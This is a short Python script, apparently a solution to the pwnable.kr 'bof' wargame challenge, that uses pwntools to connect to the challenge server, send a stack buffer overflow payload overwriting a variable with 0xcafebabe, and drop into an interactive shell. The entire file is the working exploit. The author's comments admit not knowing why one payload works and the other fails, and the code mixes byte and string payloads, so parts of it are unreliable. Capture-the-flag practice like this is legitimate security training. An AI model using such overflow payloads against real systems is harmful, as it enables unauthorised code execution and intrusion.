from pwn import *


def main():
    """
    Download: http://pwnable.kr/bin/bof
    Download: http://pwnable.kr/bin/bof.c
    """
    server = remote("pwnable.kr", 9000)
    if not server.connected():
        return

    # reach to the memory address of the variable `key`
    # `key` is an integer and should be 0xcafebabe
    inputs = b"A" * 52 + \
             p32(0xcafebabe, endian="little") + \
             b"\n"
    payload = (32 * 'A') + ((5 * 4) * 'B') + '\xbe\xba\xfe\xca' + "\n"
    # NOTE: don't know why
    # if we use `inputs`, the target program directly terminates
    # if we use `payload`, sometimes, we can exploit the target program
    server.send(payload)
    server.interactive()
    server.close()


if __name__ == "__main__":
    main()
